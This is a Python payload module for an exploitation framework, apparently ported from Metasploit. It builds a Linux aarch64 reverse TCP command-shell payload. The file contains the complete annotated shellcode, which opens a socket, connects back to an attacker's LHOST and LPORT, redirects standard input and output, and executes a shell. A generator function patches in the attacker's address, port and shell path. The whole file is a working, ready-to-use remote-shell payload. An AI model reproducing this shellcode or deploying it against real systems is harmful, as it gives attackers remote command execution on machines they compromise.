import ipaddress
import struct
from collections.abc import Mapping, Sequence

from libs.arch import ARCH_AARCH64
from libs.platform import PLATFORM_LINUX
from terasploit.module.payload import (
    SINGLE,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload):
    """Linux aarch64 Command Shell, Reverse TCP Inline."""

    NAME: str = "Linux aarch64 Command Shell, Reverse TCP Inline."
    DESCRIPTION: str = "Connect back to attacker and spawn a command shell (Linux aarch64)"
    AUTHOR: Sequence = ["4steroth - module"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.1"
    RANK: str = "normal"
    REFERENCES: Sequence = ["modules/payloads/singles/linux/aarch64/shell_reverse_tcp.rb"]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.ReverseTCP
    CACHED_SIZE: int = 152
    ARCH: Sequence = [ARCH_AARCH64]
    PLATFORM: Sequence = [PLATFORM_LINUX]
    PAYLOAD: Mapping = {
        "Offsets": {"LHOST": [132, ipaddress.IPv4Address], "LPORT": [130, ">H"], "SHELL": [136, str]},
        "Payload": [
            # Generated from external/source/shellcode/linux/aarch64/single_reverse_tcp_shell.s
            0xD2800040,  #  mov	x0, #0x2                   	// #2
            0xD2800021,  #  mov	x1, #0x1                   	// #1
            0xD2800002,  #  mov	x2, #0x0                   	// #0
            0xD28018C8,  #  mov	x8, #0xc6                  	// #198
            0xD4000001,  #  svc	#0x0
            0xAA0003E3,  #  mov	x3, x0
            0x10000341,  #  adr	x1, 80 <sockaddr>
            0xD2800202,  #  mov	x2, #0x10                  	// #16
            0xD2801968,  #  mov	x8, #0xcb                  	// #203
            0xD4000001,  #  svc	#0x0
            0x35000260,  #  cbnz	w0, 74 <exit>
            0xAA0303E0,  #  mov	x0, x3
            0xD2800002,  #  mov	x2, #0x0                   	// #0
            0xD2800001,  #  mov	x1, #0x0                   	// #0
            0xD2800308,  #  mov	x8, #0x18                  	// #24
            0xD4000001,  #  svc	#0x0
            0xD2800021,  #  mov	x1, #0x1                   	// #1
            0xD2800308,  #  mov	x8, #0x18                  	// #24
            0xD4000001,  #  svc	#0x0
            0xD2800041,  #  mov	x1, #0x2                   	// #2
            0xD2800308,  #  mov	x8, #0x18                  	// #24
            0xD4000001,  #  svc	#0x0
            0x10000180,  #  adr	x0, 88 <shell>
            0xD2800002,  #  mov	x2, #0x0                   	// #0
            0xF90003E0,  #  str	x0, [sp]
            0xF90007E2,  #  str	x2, [sp,#8]
            0x910003E1,  #  mov	x1, sp
            0xD2801BA8,  #  mov	x8, #0xdd                  	// #221
            0xD4000001,  #  svc	#0x0
            0xD2800000,  #  mov	x0, #0x0                   	// #0
            0xD2800BA8,  #  mov	x8, #0x5d                  	// #93
            0xD4000001,  #  svc	#0x0
            0x5C110002,  #  .word	0x5c110002
            0x0100007F,  #  .word	0x0100007f
            0x00000000,  #  .word	0x00000000              // shell
            0x00000000,  #  .word	0x00000000
            0x00000000,  #  .word	0x00000000
            0x00000000,  #  .word	0x00000000
        ],
    }
    OPTIONS: Sequence[str] = ["LHOST", "LPORT", "SHELL"]

    def generate(self, ctx) -> bytes:
        """Generate the payload."""
        integer_payload = self.PAYLOAD["Payload"]
        payload = bytearray(struct.pack(f"<{len(integer_payload)}I", *integer_payload))
        offsets = self.PAYLOAD["Offsets"]

        lhost_offset, lhost_converter = offsets["LHOST"]
        lport_offset, lport_format = offsets["LPORT"]
        shell_offset, _ = offsets["SHELL"]

        shell = ctx.get_option("SHELL").encode()
        if len(shell) >= 16:
            raise ValueError("The specified shell must be less than 16 bytes.")

        packed_host = lhost_converter(ctx.get_option("LHOST")).packed
        packed_port = struct.pack(lport_format, int(ctx.get_option("LPORT")))

        payload[lhost_offset : lhost_offset + len(packed_host)] = packed_host
        payload[lport_offset : lport_offset + len(packed_port)] = packed_port
        payload[shell_offset : shell_offset + len(shell)] = shell

        return bytes(payload)
